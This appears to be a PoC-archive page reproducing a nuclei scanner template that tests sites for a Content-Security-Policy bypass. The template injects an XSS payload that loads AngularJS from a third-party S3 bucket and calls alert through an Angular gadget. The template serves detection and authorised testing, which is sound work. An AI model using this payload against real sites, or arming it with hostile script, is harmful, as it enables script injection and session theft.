---
title: 'amazon-s3-elysium-csp-bypass: Content-Security-Policy Bypass - Amazon S3 Elysium'
cve: ''
severity: 中危
type: ''
vendor: ''
product: amazon s3
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amazon-s3-elysium-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/coqWgd7vcvR9w8WlBjHC5t9qwhSyP-6WiiATYraFVeEcSjd7R8MOxPNd5yba1b2aO1aIR6yQZVd9EGlOvAOLIPjYN737AASwljMmHhMeN0p7gDTq0uUGwnMswohGSw
references:
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.yeswehack.com/news/csp-bypass-smuggling-amazon-q
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://huntr.com/bounties/6cea89d1-39dc-4023-82fa-821f566b841a
- https://lab.wallarm.com/how-to-trick-csp-in-letting-you-run-whatever-you-want-73cb5ff428aa/
- https://www.fogsecurity.io/blog/s3-block-public-access-bypass
- https://kloudmint.com/amazon-connect-csp-bypass-fix-content-security-policy-violations-embed-ccp-2026/
- https://simplyexplained.com/blog/Content-security-policy-and-aws-s3-cloudfront/
---

# amazon-s3-elysium-csp-bypass: Content-Security-Policy Bypass - Amazon S3 Elysium

> 数据来源：[BiuPoC](https://poc.biu.life/ti/coqWgd7vcvR9w8WlBjHC5t9qwhSyP-6WiiATYraFVeEcSjd7R8MOxPNd5yba1b2aO1aIR6yQZVd9EGlOvAOLIPjYN737AASwljMmHhMeN0p7gDTq0uUGwnMswohGSw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：amazon s3
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: amazon-s3-elysium-csp-bypass

info:
  name: Content-Security-Policy Bypass - Amazon S3 Elysium
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,amazon-s3-elysium,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "amazonaws.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: amazon_s3_elysium_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="//elysiumwebsite.s3.amazonaws.com/uploads/blog-media/rockstar/angular.min.js"></script><div ng-app ng-csp><div ng-focus="x=$event;" id=f tabindex=0>foo</div><div ng-repeat="(key, value) in x.view"><div ng-if="key == \'window\'">{{ [1].reduce(value.alert, 1); }}</div></div></div></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "amazon_s3_elysium_csp_xss == true"
# digest: 4a0a00473045022006d5ee42817d4fcd8546175b6728788bbf9df96626befa0c9d00ac0f32a7a8e2022100fbc4c55e81a65a373b4b28deb93171a5e1e5f70856970e9a3886ffa8d86fd5fb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_amazon-s3-elysium-csp-bypass-content-security-policy-bypass-amazon-s3-elysium.yaml`](../../pocs/2025/2025_amazon-s3-elysium-csp-bypass-content-security-policy-bypass-amazon-s3-elysium.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amazon-s3-elysium-csp-bypass.yaml
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.yeswehack.com/news/csp-bypass-smuggling-amazon-q
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://huntr.com/bounties/6cea89d1-39dc-4023-82fa-821f566b841a
- https://lab.wallarm.com/how-to-trick-csp-in-letting-you-run-whatever-you-want-73cb5ff428aa/
- https://www.fogsecurity.io/blog/s3-block-public-access-bypass
- https://kloudmint.com/amazon-connect-csp-bypass-fix-content-security-policy-violations-embed-ccp-2026/
- https://simplyexplained.com/blog/Content-security-policy-and-aws-s3-cloudfront/
